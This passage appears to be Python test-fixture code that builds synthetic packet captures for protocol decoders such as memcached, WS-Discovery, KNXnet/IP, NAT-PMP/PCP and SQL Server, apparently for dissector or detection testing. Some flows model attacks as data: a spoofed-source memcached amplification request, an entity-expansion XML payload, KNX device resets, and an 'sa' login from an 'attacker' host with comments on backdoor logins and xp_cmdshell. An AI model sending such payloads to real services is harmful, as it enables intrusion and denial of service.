            + tcp_segments(TACACS_NAS2, TACACS_SERVER, 42101, 49, encrypted))


def write_tacacs_pcap(path):
    write_pcap(path, tacacs_packets())


# ---------------------------------------------------------------- RakNet
#
# A Minecraft Bedrock client (CLIENT:41980) pings RAKNET_SERVER:19132,
# whose pong advertises it (Lab Server, 1.21.20, 3 of 10 players), then
# opens a connection (MTU 1464) and exchanges datagrams. RAKNET_SCANNER's
# ping gets no answer, and RAKNET_NOISE sends random bytes to the port.

RAKNET_SERVER, RAKNET_SCANNER, RAKNET_NOISE = '10.1.0.92', '10.1.0.93', '10.1.0.94'
_RAKNET_MAGIC = bytes.fromhex('00ffff00fefefefefdfdfdfd12345678')
RAKNET_ADVERTISEMENT = 'MCPE;Lab Server;712;1.21.20;3;10;13253860892328930865;Bedrock level;Survival;1;19132;19133;'


def raknet_packets():
    client_guid, server_guid = bytes.fromhex('1122334455667788'), bytes.fromhex('a1a2a3a4a5a6a7a8')
    ad = RAKNET_ADVERTISEMENT.encode()
    address = lambda ip, port: b'\x04' + bytes(255 - int(x) for x in ip.split('.')) + struct.pack('!H', port)
    exchange = [
        (True, b'\x01' + struct.pack('!Q', 1000) + _RAKNET_MAGIC + client_guid),
        (False, b'\x1c' + struct.pack('!Q', 1000) + server_guid + _RAKNET_MAGIC + struct.pack('!H', len(ad)) + ad),
        (True, b'\x05' + _RAKNET_MAGIC + b'\x0b' + b'\x00' * (1464 - 28 - 18)),
        (False, b'\x06' + _RAKNET_MAGIC + server_guid + b'\x00' + struct.pack('!H', 1464)),
        (True, b'\x07' + _RAKNET_MAGIC + address(RAKNET_SERVER, 19132) + struct.pack('!H', 1464) + client_guid),
        (False, b'\x08' + _RAKNET_MAGIC + server_guid + address(CLIENT, 41980) + struct.pack('!H', 1464) + b'\x00'),
        (True, b'\x84\x00\x00\x00\x40\x00\x90\x00\x00\x00\x09' + client_guid),
        (False, b'\xc0\x00\x01\x01\x00\x00\x00'),
        (False, b'\x84\x00\x00\x00\x40\x00\x90\x00\x00\x00\x10' + server_guid),
        (True, b'\xc0\x00\x01\x01\x00\x00\x00')]
    out = [(CLIENT, RAKNET_SERVER, 41980, 19132, p) if to_server else (RAKNET_SERVER, CLIENT, 19132, 41980, p)
           for to_server, p in exchange]
    out.append((RAKNET_SCANNER, RAKNET_SERVER, 41990, 19132, b'\x01' + struct.pack('!Q', 0) + _RAKNET_MAGIC + bytes(8)))
    out.append((RAKNET_NOISE, RAKNET_SERVER, 58787, 19132, bytes.fromhex('1cdd94e7c286f93e25c4415a76e1a16dd1afc9ce37cb')))
    return [_udp_packet(*p) for p in out]


def write_raknet_pcap(path):
    write_pcap(path, raknet_packets())


# ---------------------------------------------------------------- memcached
#
# Shaped on a capture of memcached 1.6.38. CLIENT:41600 uses the text
# protocol: version, a session stored, read and deleted, a counter, a
# command memcached doesn't know, and flush_all. CLIENT:41601 stores a
# 3000-byte value whose lines look like commands. CLIENT:41602 asks for
# stats over TCP, CLIENT:41603 speaks the binary protocol. Over UDP,
# MEMCACHE_VICTIM:41700 (a forged source, as an attack's would be) asks
# for stats and gets three datagrams back; a scanner's stats items gets
# nothing, another sends random bytes to the port, and one random-byte
# packet comes from port 11211 itself.

MEMCACHE_SERVER, MEMCACHE_VICTIM, MEMCACHE_SCANNER = '198.51.100.97', '10.1.0.81', '10.1.0.82'


def _memcache_udp(request_id, seq, total, payload):
    return struct.pack('!HHHH', request_id, seq, total, 0) + payload


def _memcache_binary(magic, opcode, key=b'', extras=b'', value=b'', status=0, opaque=0):
    return struct.pack('!BBHBBHIIQ', magic, opcode, len(key), len(extras), 0, status,
                       len(key) + len(extras) + len(value), opaque, 0) + extras + key + value


def memcache_packets():
    text = [(True, b'version\r\n'), (False, b'VERSION 1.6.38\r\n'),
            (True, b'set session:4711 0 3600 16\r\n{"user":"alice"}\r\n'), (False, b'STORED\r\n'),
            (True, b'get session:4711\r\n'), (False, b'VALUE session:4711 0 16\r\n{"user":"alice"}\r\nEND\r\n'),
            (True, b'incr hits 1\r\n'), (False, b'NOT_FOUND\r\n'), (True, b'add hits 0 0 1\r\n5\r\n'),
            (False, b'STORED\r\n'), (True, b'incr hits 3\r\n'), (False, b'8\r\n'),
            (True, b'delete session:4711\r\n'), (False, b'DELETED\r\n'), (True, b'bogus\r\n'), (False, b'ERROR\r\n'),
            (True, b'flush_all\r\n'), (False, b'OK\r\n')]
    value = (b'flush_all\r\nshutdown\r\n' * 150)[:3000]
    blob = [(True, b'set blob 0 0 3000\r\n' + value + b'\r\n'), (False, b'STORED\r\n')]
    stats_reply = b''.join(b'STAT %s %s\r\n' % (k, v) for k, v in (
        (b'pid', b'1'), (b'uptime', b'86400'), (b'version', b'1.6.38'), (b'curr_connections', b'12'),
        (b'curr_items', b'52310'), (b'total_items', b'913204'), (b'bytes', b'48211904'))) + b'END\r\n'
    stats = [(True, b'stats\r\n'), (False, stats_reply)]
    binary = [(True, _memcache_binary(0x80, 0x0b, opaque=1)), (False, _memcache_binary(0x81, 0x0b, value=b'1.6.38', opaque=1)),
              (True, _memcache_binary(0x80, 0x01, b'bin:key', struct.pack('!II', 0, 0), b'binary value', opaque=2)),
              (False, _memcache_binary(0x81, 0x01, opaque=2)),
              (True, _memcache_binary(0x80, 0x00, b'nope', opaque=3)),
              (False, _memcache_binary(0x81, 0x00, value=b'Not found', status=1, opaque=3))]
    big = b''.join(b'STAT items:%d:number %d\r\n' % (i, i * 7) for i in range(1, 400)) + b'END\r\n'
    parts = [big[i:i + 1400] for i in range(0, len(big), 1400)]
    out = (tcp_segments(CLIENT, MEMCACHE_SERVER, 41600, 11211, text) + tcp_segments(CLIENT, MEMCACHE_SERVER, 41601, 11211, blob)
           + tcp_segments(CLIENT, MEMCACHE_SERVER, 41602, 11211, stats) + tcp_segments(CLIENT, MEMCACHE_SERVER, 41603, 11211, binary))
    udp = [(MEMCACHE_VICTIM, MEMCACHE_SERVER, 41700, 11211, _memcache_udp(0x1234, 0, 1, b'stats items\r\n'))]
    udp += [(MEMCACHE_SERVER, MEMCACHE_VICTIM, 11211, 41700, _memcache_udp(0x1234, i, len(parts), part))
            for i, part in enumerate(parts)]
    udp += [(MEMCACHE_SCANNER, MEMCACHE_SERVER, 41800, 11211, _memcache_udp(0, 0, 1, b'stats items\r\n')),
            (MEMCACHE_SCANNER, MEMCACHE_SERVER, 41801, 11211, bytes.fromhex('392e3419365d673a1a1d6d75570211')),
            (MEMCACHE_SCANNER, MEMCACHE_SERVER, 11211, 8081, bytes.fromhex('5c2e50616a0e557f330a1f13acef'))]
    return out + [_udp_packet(*p) for p in udp]


def write_memcache_pcap(path):
    write_pcap(path, memcache_packets())


# ---------------------------------------------------------------- WS-Discovery
#
# Shaped on Windows', printers' and ONVIF cameras' WS-Discovery and an
# internet scanner's probes. CLIENT:53273 multicasts a Probe for devices,
# twice (SOAP over UDP repeats it); WSD_PRINTER answers twice, WSD_CAMERA
# once - each straight back to CLIENT. CLIENT:53274 asks to Resolve an
# endpoint nobody answers for. WSD_PRINTER says Hello (twice), WSD_CAMERA
# Bye, and WSD_CAMERA sends CLIENT:53000 ProbeMatches for a probe from
# before the capture. WSD_SCANNER sends WSD_PRINTER broken XML, which it
# answers with a SOAP fault; a Probe straight to WSD_CAMERA, which answers
# it; and WSD_QUIET an ONVIF command and a Probe with a DTD, neither
# answered.

WSD_PRINTER, WSD_CAMERA, WSD_QUIET, WSD_SCANNER = '10.1.0.120', '10.1.0.121', '10.1.0.122', '198.51.100.66'
WSD_GROUP = '239.255.255.250'
_WSD_NS = ('xmlns:soap="http://www.w3.org/2003/05/soap-envelope" '
           'xmlns:wsa="http://schemas.xmlsoap.org/ws/2004/08/addressing" '
           'xmlns:wsd="http://schemas.xmlsoap.org/ws/2005/04/discovery" '
           'xmlns:wsdp="http://schemas.xmlsoap.org/ws/2006/02/devprof"')
_WSD_ACTION = 'http://schemas.xmlsoap.org/ws/2005/04/discovery/'


def _wsd(action, message_id, body, relates_to=None, extra_ns=''):
    relates = f'<wsa:RelatesTo>{relates_to}</wsa:RelatesTo>' if relates_to else ''
    action = action if action.startswith('http') else _WSD_ACTION + action
    return (f'<?xml version="1.0" encoding="utf-8"?><soap:Envelope {_WSD_NS}{extra_ns}><soap:Header>'
            f'<wsa:To>urn:schemas-xmlsoap-org:ws:2005:04:discovery</wsa:To><wsa:Action>{action}</wsa:Action>'
            f'<wsa:MessageID>{message_id}</wsa:MessageID>{relates}</soap:Header><soap:Body>{body}</soap:Body>'
            '</soap:Envelope>').encode()


def _wsd_device(endpoint, types, xaddrs, scopes=''):
    scopes = f'<wsd:Scopes>{scopes}</wsd:Scopes>' if scopes else ''
    return (f'<wsa:EndpointReference><wsa:Address>{endpoint}</wsa:Address></wsa:EndpointReference>'
            f'<wsd:Types>{types}</wsd:Types>{scopes}<wsd:XAddrs>{xaddrs}</wsd:XAddrs>'
            '<wsd:MetadataVersion>3</wsd:MetadataVersion>')


WSD_PROBE_ID = 'urn:uuid:09e170df-0e84-4b40-b806-adffcc61d3a8'
WSD_PRINTER_ID = 'urn:uuid:e762ae39-f18a-00e7-ba68-e9ffd915458c'
WSD_CAMERA_ID = 'urn:uuid:5a0bd2c4-8f11-4c1a-9e57-2bb1c0ffee01'


def wsd_packets():
    printer = _wsd_device(WSD_PRINTER_ID, 'wsdp:Device wprt:PrintDeviceType',
                          f'http://{WSD_PRINTER}:5357/{WSD_PRINTER_ID[9:]}/')
    printer_ns = ' xmlns:wprt="http://schemas.microsoft.com/windows/2006/08/wdp/print"'
    camera = _wsd_device(WSD_CAMERA_ID, 'dn:NetworkVideoTransmitter',
                         f'http://{WSD_CAMERA}/onvif/device_service',
                         'onvif://www.onvif.org/type/video_encoder onvif://www.onvif.org/name/Lobby')
    camera_ns = ' xmlns:dn="http://www.onvif.org/ver10/network/wsdl"'
    probe = _wsd('Probe', WSD_PROBE_ID, '<wsd:Probe><wsd:Types>wsdp:Device</wsd:Types></wsd:Probe>')
    printer_match = _wsd('ProbeMatches', 'urn:uuid:3e6b1e35-297a-4af0-8f57-45e8d1ca5e84',
                         f'<wsd:ProbeMatches><wsd:ProbeMatch>{printer}</wsd:ProbeMatch></wsd:ProbeMatches>',
                         WSD_PROBE_ID, printer_ns)
    camera_match = _wsd('ProbeMatches', 'urn:uuid:7c1f0a2e-0000-4000-8000-000000000001',
                        f'<wsd:ProbeMatches><wsd:ProbeMatch>{camera}</wsd:ProbeMatch></wsd:ProbeMatches>',
                        WSD_PROBE_ID, camera_ns)
    resolve = _wsd('Resolve', 'urn:uuid:3d75d555-3015-4048-9973-130e6d70835f',
                   '<wsd:Resolve><wsa:EndpointReference><wsa:Address>uuid:4509a320-0048-00f7-00f3-0025074f4777'
                   '</wsa:Address></wsa:EndpointReference></wsd:Resolve>')
    hello = _wsd('Hello', 'urn:uuid:260695e4-8be1-40b0-925d-23245e80baca', f'<wsd:Hello>{printer}</wsd:Hello>',
                 extra_ns=printer_ns)
    bye = _wsd('Bye', 'urn:uuid:44a1c5b0-0000-4000-8000-000000000002',
               f'<wsd:Bye><wsa:EndpointReference><wsa:Address>{WSD_CAMERA_ID}</wsa:Address>'
               '</wsa:EndpointReference></wsd:Bye>')
    stale_match = _wsd('ProbeMatches', 'urn:uuid:7c1f0a2e-0000-4000-8000-000000000003',
                       f'<wsd:ProbeMatches><wsd:ProbeMatch>{camera}</wsd:ProbeMatch></wsd:ProbeMatches>',
                       'urn:uuid:00000000-0000-4000-8000-0000000000ff', camera_ns)
    fault = (b'<?xml version="1.0" encoding="UTF-8"?><SOAP-ENV:Envelope '
             b'xmlns:SOAP-ENV="http://www.w3.org/2003/05/soap-envelope"><SOAP-ENV:Body><SOAP-ENV:Fault>'
             b'<SOAP-ENV:Code><SOAP-ENV:Value>SOAP-ENV:Sender</SOAP-ENV:Value></SOAP-ENV:Code><SOAP-ENV:Reason>'
             b'<SOAP-ENV:Text xml:lang="en">Validation constraint violation: tag name or namespace mismatch in '
             b'element &lt;:&gt;</SOAP-ENV:Text></SOAP-ENV:Reason></SOAP-ENV:Fault></SOAP-ENV:Body>'
             b'</SOAP-ENV:Envelope>')
    direct_probe = _wsd('Probe', 'urn:uuid:21cfb295-30f2-4150-8953-1c823f392109',
                        '<wsd:Probe><wsd:Types>wsdp:Device</wsd:Types></wsd:Probe>')
    direct_match = _wsd('ProbeMatches', 'urn:uuid:7c1f0a2e-0000-4000-8000-000000000004',
                        f'<wsd:ProbeMatches><wsd:ProbeMatch>{camera}</wsd:ProbeMatch></wsd:ProbeMatches>',
                        'urn:uuid:21cfb295-30f2-4150-8953-1c823f392109', camera_ns)
    dtd = (b'<?xml version="1.0"?><!DOCTYPE lolz [<!ENTITY lol "lol"><!ENTITY lol2 "&lol;&lol;&lol;">]>'
           b'<soap:Envelope xmlns:soap="http://www.w3.org/2003/05/soap-envelope"><soap:Body>&lol2;</soap:Body>'
           b'</soap:Envelope>')
    udp = [(CLIENT, WSD_GROUP, 53273, 3702, probe), (CLIENT, WSD_GROUP, 53273, 3702, probe),
           (WSD_PRINTER, CLIENT, 3702, 53273, printer_match), (WSD_PRINTER, CLIENT, 3702, 53273, printer_match),
           (WSD_CAMERA, CLIENT, 3702, 53273, camera_match),
           (CLIENT, WSD_GROUP, 53274, 3702, resolve),
           (WSD_PRINTER, WSD_GROUP, 3702, 3702, hello), (WSD_PRINTER, WSD_GROUP, 3702, 3702, hello),
           (WSD_CAMERA, WSD_GROUP, 3702, 3702, bye),
           (WSD_CAMERA, CLIENT, 3702, 53000, stale_match),
           (WSD_SCANNER, WSD_PRINTER, 40961, 3702, b'<:>'), (WSD_PRINTER, WSD_SCANNER, 3702, 40961, fault),
           (WSD_SCANNER, WSD_CAMERA, 40962, 3702, direct_probe), (WSD_CAMERA, WSD_SCANNER, 3702, 40962, direct_match),
           (WSD_SCANNER, WSD_QUIET, 40963, 3702, b'<tds:GetDeviceInformation />'),
           (WSD_SCANNER, WSD_QUIET, 40964, 3702, dtd)]
    return [_udp_packet(*p) for p in udp]


def write_wsd_pcap(path):
    write_pcap(path, wsd_packets())


# ---------------------------------------------------------------- Small services (echo, daytime, chargen, time)
#
# Shaped on the internet scanners' probes in malware-traffic-analysis.net's
# web server captures and on what an old router's small servers answer.
# SMALL_SCANNER sends SMALL_ROUTER one UDP datagram for each of chargen
# (answered with 7 lines), echo (bounced back), daytime and time (each
# answered with its clock), and SMALL_QUIET a chargen probe nothing
# answers. CLIENT connects to SMALL_ROUTER's TCP daytime and chargen.

SMALL_ROUTER, SMALL_QUIET, SMALL_SCANNER = '10.1.0.140', '10.1.0.141', '198.51.100.88'
SMALL_DAYTIME = b'Monday, December 14, 2026 10:15:00-PST\r\n'
SMALL_TIME = 1797261300          # 2026-12-14T15:15:00Z, as a Unix time
_CHARGEN_RING = bytes(range(33, 127))


def _chargen_lines(count, start=0):
    return b''.join(bytes(_CHARGEN_RING[(start + i + j) % len(_CHARGEN_RING)] for j in range(72)) + b'\r\n'
                    for i in range(count))


def small_service_packets():
    time_answer = struct.pack('!I', SMALL_TIME + 2208988800)
    udp = [(SMALL_SCANNER, SMALL_ROUTER, 40001, 19, b'\x00'), (SMALL_ROUTER, SMALL_SCANNER, 19, 40001, _chargen_lines(7)),
           (SMALL_SCANNER, SMALL_ROUTER, 40002, 7, b'shadowserver echo test\n'),
           (SMALL_ROUTER, SMALL_SCANNER, 7, 40002, b'shadowserver echo test\n'),
           (SMALL_SCANNER, SMALL_ROUTER, 40003, 13, b'\n'), (SMALL_ROUTER, SMALL_SCANNER, 13, 40003, SMALL_DAYTIME),
           (SMALL_SCANNER, SMALL_ROUTER, 40004, 37, b'\n'), (SMALL_ROUTER, SMALL_SCANNER, 37, 40004, time_answer),
           (SMALL_SCANNER, SMALL_QUIET, 40005, 19, b'\x00')]
    return ([_udp_packet(*p) for p in udp]
            + tcp_segments(CLIENT, SMALL_ROUTER, 41700, 13, [(False, SMALL_DAYTIME)])
            + tcp_segments(CLIENT, SMALL_ROUTER, 41701, 19, [(False, _chargen_lines(2)), (False, _chargen_lines(2, 2))]))


def write_small_service_pcap(path):
    write_pcap(path, small_service_packets())


# ---------------------------------------------------------------- NAT-PMP and PCP
#
# Shaped on miniupnpd's NAT-PMP and PCP answers and on the internet
# scanners' probes in malware-traffic-analysis.net's web server captures.
# On the LAN, CLIENT asks PCP_GATEWAY (10.1.0.1) for its external address,
# to map TCP 51413 (twice - NAT-PMP retries), to MAP UDP 3074 over PCP, and
# to delete the TCP mapping; the gateway announces its address to
# 224.0.0.1:5350. From the internet, PCP_SCANNER asks the gateway's WAN
# address (PCP_GATEWAY_WAN) for its external address (padded to 4 bytes)
# and to map TCP 3389, both granted; sends PCP_OTHER a PCP ANNOUNCE, which
# it answers with NAT-PMP's unsupported version, and a TFTP read request;
# and sends PCP_QUIET a NAT-PMP request and a PCP MAP with a THIRD_PARTY
# option, neither answered.

PCP_GATEWAY, PCP_GATEWAY_WAN, PCP_OTHER, PCP_QUIET = '10.1.0.1', '203.0.113.5', '203.0.113.9', '203.0.113.10'
PCP_SCANNER = '198.51.100.89'
PCP_NONCE = bytes.fromhex('dd4d2977279f09812be8b64e')


def _mapped4(address):
    return b'\0' * 10 + b'\xff\xff' + socket.inet_aton(address)


def _natpmp_map(op, internal, external, lifetime):
    return struct.pack('!BBHHHI', 0, op, 0, internal, external, lifetime)


def _natpmp_reply(op, result, epoch, rest):
    return struct.pack('!BBHI', 0, 128 + op, result, epoch) + rest


def _pcp_request(op, lifetime, client, body=b'', options=b''):
    return struct.pack('!BBHI', 2, op, 0, lifetime) + _mapped4(client) + body + options


def _pcp_map(proto, internal, external, address):
    return PCP_NONCE + struct.pack('!B3xHH', proto, internal, external) + _mapped4(address)


def pcp_packets():
    gateway_address = socket.inet_aton(PCP_GATEWAY_WAN)
    pcp_map = _pcp_request(1, 3600, CLIENT, _pcp_map(17, 3074, 0, '0.0.0.0'))
    pcp_mapped = (struct.pack('!BBBBII', 2, 0x81, 0, 0, 3600, 1002) + b'\0' * 12
                  + _pcp_map(17, 3074, 3074, PCP_GATEWAY_WAN))
    third_party = struct.pack('!BBH', 1, 0, 16) + _mapped4(CLIENT)
    udp = [(CLIENT, PCP_GATEWAY, 40100, 5351, b'\x00\x00'),
           (PCP_GATEWAY, CLIENT, 5351, 40100, _natpmp_reply(0, 0, 1000, gateway_address)),
           (CLIENT, PCP_GATEWAY, 40101, 5351, _natpmp_map(2, 51413, 51413, 7200)),
           (CLIENT, PCP_GATEWAY, 40101, 5351, _natpmp_map(2, 51413, 51413, 7200)),
           (PCP_GATEWAY, CLIENT, 5351, 40101, _natpmp_reply(2, 0, 1001, struct.pack('!HHI', 51413, 51413, 7200))),
           (CLIENT, PCP_GATEWAY, 40102, 5351, pcp_map), (PCP_GATEWAY, CLIENT, 5351, 40102, pcp_mapped),
           (CLIENT, PCP_GATEWAY, 40103, 5351, _natpmp_map(2, 51413, 0, 0)),
           (PCP_GATEWAY, CLIENT, 5351, 40103, _natpmp_reply(2, 0, 1003, struct.pack('!HHI', 51413, 0, 0))),
           (PCP_GATEWAY, '224.0.0.1', 5351, 5350, _natpmp_reply(0, 0, 1004, gateway_address)),
           (PCP_SCANNER, PCP_GATEWAY_WAN, 40200, 5351, b'\x00\x00\x00\x00'),
           (PCP_GATEWAY_WAN, PCP_SCANNER, 5351, 40200, _natpmp_reply(0, 0, 1005, gateway_address)),
           (PCP_SCANNER, PCP_GATEWAY_WAN, 40201, 5351, _natpmp_map(2, 3389, 3389, 600)),
           (PCP_GATEWAY_WAN, PCP_SCANNER, 5351, 40201, _natpmp_reply(2, 0, 1006, struct.pack('!HHI', 3389, 3389, 600))),
           (PCP_SCANNER, PCP_OTHER, 40202, 5351, _pcp_request(0, 0, '0.0.0.0')),
           (PCP_OTHER, PCP_SCANNER, 5351, 40202, _natpmp_reply(0, 1, 5, b'\0' * 4)),
           (PCP_SCANNER, PCP_OTHER, 40203, 5351, b'\x00\x01hello.txt\x00netascii\x00'),
           (PCP_SCANNER, PCP_QUIET, 40204, 5351, b'\x00\x00'),
           (PCP_SCANNER, PCP_QUIET, 40205, 5351, _pcp_request(1, 600, '0.0.0.0', _pcp_map(6, 22, 22, '0.0.0.0'),
                                                              third_party))]
    return [_udp_packet(*p) for p in udp]


def write_pcp_pcap(path):
    write_pcap(path, pcp_packets())


# ---------------------------------------------------------------- KNXnet/IP
#
# KNX_GATEWAY is an IP interface, 1.1.250 on the bus. KNX_SCANNER asks it
# to describe itself (it does), then opens a tunnel without NAT details
# (accepted on channel 7, tunnel address 1.1.250) and through it writes
# group addresses 1/2/3 (on) and 2/1/10 (a 2-byte setpoint), reads 1/2/4,
# writes a new individual address, master-resets device 1.1.5 and writes
# its memory, and disconnects; a second tunnel is refused (no more
# connections). CLIENT:3671 multicasts a search, which KNX_GATEWAY answers
# straight back; CLIENT:50001 opens a device-management connection and
# writes a property. KNX_ROUTER routes a telegram from 1.1.20 writing 0/0/1
# and one reading 0/0/2 to the multicast group, and KNX_SECURE_ROUTER sends
# KNX IP Secure (a real Secure Wrapper, from Wireshark's samples).

KNX_GATEWAY, KNX_ROUTER, KNX_SECURE_ROUTER, KNX_SCANNER = '10.1.0.130', '10.1.0.131', '10.1.0.132', '198.51.100.70'
KNX_GROUP = '224.0.23.12'


def _knxip(service, body):
    return struct.pack('!BBHH', 6, 0x10, service, 6 + len(body)) + body


def _knx_hpai(ip='0.0.0.0', port=0):
    return struct.pack('!BB4sH', 8, 1, socket.inet_aton(ip), port)


def _knx_address(text):
    if '/' in text:
        main, middle, sub = (int(x) for x in text.split('/'))
        return (main << 11) | (middle << 8) | sub
    area, line, device = (int(x) for x in text.split('.'))
    return (area << 12) | (line << 8) | device


def _cemi_data(source, destination, tpdu, code=0x11):
    group = '/' in destination
    return struct.pack('!BBBBHHB', code, 0, 0xbc, 0xe0 if group else 0x60, _knx_address(source),
                       _knx_address(destination), len(tpdu) - 1) + tpdu


def _knx_device_dib(name):
    return (struct.pack('!BBBBHH', 0x36, 0x01, 0x02, 0x00, _knx_address('1.1.250'), 0)
            + bytes.fromhex('00c5010203ff') + socket.inet_aton(KNX_GROUP) + bytes.fromhex('00c501aa0b0c')
            + name.encode().ljust(30, b'\0') + bytes.fromhex('0a020202030204020502'))


def knxip_packets():
    dibs = _knx_device_dib('Office IP Interface')
    tunnel = lambda seq, cemi: _knxip(0x0420, bytes([4, 7, seq, 0]) + cemi)    # noqa: E731
    telegrams = [
        _cemi_data('1.1.250', '1/2/3', b'\x00\x81'),
        _cemi_data('1.1.250', '2/1/10', b'\x00\x80\x0c\x1a'),
        _cemi_data('1.1.250', '1/2/4', b'\x00\x00'),
        _cemi_data('1.1.250', '0/0/0', b'\x00\xc0\x11\x05'),
        _cemi_data('1.1.250', '1.1.5', b'\x03\x81\x01\x00'),
        _cemi_data('1.1.250', '1.1.5', b'\x42\x82\x01\x04\xaa\xbb'),
    ]
    scanner = [(True, _knxip(0x0203, _knx_hpai(KNX_SCANNER, 3672))), (False, _knxip(0x0204, dibs))]
    tunnel_flow = [(True, _knxip(0x0205, _knx_hpai() + _knx_hpai() + b'\x04\x04\x02\x00')),
                   (False, _knxip(0x0206, b'\x07\x00' + _knx_hpai(KNX_GATEWAY, 3671) + b'\x04\x04\x11\xfa'))]
    for seq, telegram in enumerate(telegrams):
        tunnel_flow += [(True, tunnel(seq, telegram)), (False, _knxip(0x0421, bytes([4, 7, seq, 0])))]
    tunnel_flow += [(True, _knxip(0x0209, b'\x07\x00' + _knx_hpai())), (False, _knxip(0x020a, b'\x07\x00'))]
    refused = [(True, _knxip(0x0205, _knx_hpai() + _knx_hpai() + b'\x04\x04\x02\x00')),
               (False, _knxip(0x0206, b'\x00\x24'))]
    management = [(True, _knxip(0x0205, _knx_hpai(CLIENT, 50001) + _knx_hpai(CLIENT, 50001) + b'\x02\x03')),
                  (False, _knxip(0x0206, b'\x08\x00' + _knx_hpai(KNX_GATEWAY, 3671) + b'\x02\x03')),
                  (True, _knxip(0x0310, bytes([4, 8, 0, 0]) + bytes.fromhex('f6000b0134100100'))),
                  (False, _knxip(0x0311, bytes([4, 8, 0, 0])))]
    secure = bytes.fromhex('0610095000370000000107966f52ffffffffffff00036489b353e7a31fb72d51d5051e5c1c9fa12b510f'
                           '2ece96b3a7c8badfb5df79483b')
    udp = [(src, dst, sport, dport, payload) for flow in (
        [(KNX_SCANNER, KNX_GATEWAY, 3672, 3671, p) if c else (KNX_GATEWAY, KNX_SCANNER, 3671, 3672, p) for c, p in scanner],
        [(KNX_SCANNER, KNX_GATEWAY, 40000, 3671, p) if c else (KNX_GATEWAY, KNX_SCANNER, 3671, 40000, p)
         for c, p in tunnel_flow],
        [(KNX_SCANNER, KNX_GATEWAY, 40001, 3671, p) if c else (KNX_GATEWAY, KNX_SCANNER, 3671, 40001, p) for c, p in refused],
        [(CLIENT, KNX_GROUP, 3671, 3671, _knxip(0x0201, _knx_hpai(CLIENT, 3671))),
         (KNX_GATEWAY, CLIENT, 3671, 3671, _knxip(0x0202, _knx_hpai(KNX_GATEWAY, 3671) + dibs))],
        [(CLIENT, KNX_GATEWAY, 50001, 3671, p) if c else (KNX_GATEWAY, CLIENT, 3671, 50001, p) for c, p in management],
        [(KNX_ROUTER, KNX_GROUP, 3671, 3671, _knxip(0x0530, _cemi_data('1.1.20', '0/0/1', b'\x00\x80', 0x29))),
         (KNX_ROUTER, KNX_GROUP, 3671, 3671, _knxip(0x0530, _cemi_data('1.1.20', '0/0/2', b'\x00\x00', 0x29)))],
        [(KNX_SECURE_ROUTER, KNX_GROUP, 3671, 3671, secure)]) for (src, dst, sport, dport, payload) in flow]
    return [_udp_packet(*p) for p in udp]


def write_knxip_pcap(path):
    write_pcap(path, knxip_packets())


# ---------------------------------------------------------------- Microsoft SQL Server (TDS)
#
# Shaped on a capture of SQL Server 2022 (16.0.4305) and python-tds.
# CLIENT:42400 logs in as sa with the wrong password (18456), encryption
# not supported on either side. CLIENT:42401 logs in as sa (Str0ng!Passw0rd)
# from SQLCMD on host attacker, reads the logins' password hashes, creates
# a login (Bd00r!x9z) and makes it sysadmin, turns on xp_cmdshell and
# runs it (refused: 15281), drops a database, runs a query through
# sp_executesql and calls a stored procedure. CLIENT:42402 encrypts only
# its login - the user hidden, the SQL after it not. CLIENT:42403's server
# requires encryption: the pre-login is all there is.

MSSQL_SERVER = '198.51.100.100'


def _tds(kind, payload, packet=1):
    return struct.pack('!BBHHBB', kind, 0x01, 8 + len(payload), 0, packet, 0) + payload


def _tds_prelogin(kind, encryption):
    options = [(0, bytes.fromhex('100010d10000')), (1, bytes([encryption])), (2, b'\x00'), (3, b'\x00\x00\x00\x00'),
               (4, b'\x00')]
    at, head, data = 5 * len(options) + 1, b'', b''
    for token, value in options:
        head += struct.pack('!BHH', token, at + len(data), len(value))
        data += value
    return _tds(kind, head + b'\xff' + data)


def _tds_obfuscate(password):
    return bytes((((b << 4) & 0xf0) | (b >> 4)) ^ 0xa5 for b in password.encode('utf-16-le'))


def _tds_login7(user, password, database='master'):
    values = [('attacker', None), (user, None), (password, 'password'), ('SQLCMD', None), ('198.51.100.100', None),
              ('', None), ('Python TDS Library', None), ('', None), (database, None)]
    at, offsets, data = 94, b'', b''
    for text, kind in values:
        raw = _tds_obfuscate(text) if kind else text.encode('utf-16-le')
        offsets += struct.pack('<HH', at + len(data), len(text))
        data += raw
    offsets += b'\x00' * 6 + struct.pack('<HHHHHHI', at + len(data), 0, at + len(data), 0, at + len(data), 0, 0)
    head = struct.pack('<IIIIII', 94 + len(data), 0x74000004, 4096, 7, 4242, 0) + bytes([0xe0, 0x03, 0, 0]) + struct.pack('<iI', 0, 0x409)
    return _tds(0x10, head + offsets + data)


def _tds_loginack():
    name = 'Microsoft SQL Server'.encode('utf-16-le')
    body = b'\x01' + struct.pack('>I', 0x74000004) + bytes([len(name) // 2]) + name + bytes([16, 0, 0x10, 0xd1])
    return b'\xad' + struct.pack('<H', len(body)) + body


def _tds_done(rows=0, error=False):
    return b'\xfd' + struct.pack('<HHQ', (0x10 if rows else 0) | (0x02 if error else 0), 0xc1, rows)


def _tds_error(number, message, severity=14):
    text = message.encode('utf-16-le')
    server = 'sqlsrv'.encode('utf-16-le')
    body = struct.pack('<IBB', number, 1, severity) + struct.pack('<H', len(text) // 2) + text + bytes([len(server) // 2]) + server + b'\x00' + struct.pack('<I', 1)
    return b'\xaa' + struct.pack('<H', len(body)) + body


_TDS_HEADERS = struct.pack('<IIHQI', 22, 18, 2, 0, 1)


def _tds_batch(sql):
    return _tds(1, _TDS_HEADERS + sql.encode('utf-16-le'))


def _tds_executesql(sql):
    text = sql.encode('utf-16-le')
    params = 'N\'@P1 nvarchar(4000)\''.encode('utf-16-le')
    statement = b'\x00\x00\xe7\xff\xff\x09\x04\xd0\x00\x34' + b'\xfe' + b'\xff' * 7 + struct.pack('<I', len(text)) + text + b'\x00' * 4
    declaration = b'\x00\x00\xe7\x40\x1f\x09\x04\xd0\x00\x34' + struct.pack('<H', len(params)) + params
    return _tds(3, _TDS_HEADERS + b'\xff\xff\x0a\x00\x00\x00' + statement + declaration)


def _tds_procedure(name):
    text = name.encode('utf-16-le')
    return _tds(3, _TDS_HEADERS + struct.pack('<H', len(text) // 2) + text + b'\x00\x00')


def mssql_packets():
    failed = [(True, _tds_prelogin(0x12, 2)), (False, _tds_prelogin(4, 2)), (True, _tds_login7('sa', 'WrongPassword1')),
              (False, _tds(4, _tds_error(18456, "Login failed for user 'sa'.") + _tds_done(error=True)))]
    session = [(True, _tds_prelogin(0x12, 2)), (False, _tds_prelogin(4, 2)), (True, _tds_login7('sa', 'Str0ng!Passw0rd')),
               (False, _tds(4, _tds_loginack() + _tds_done()))]
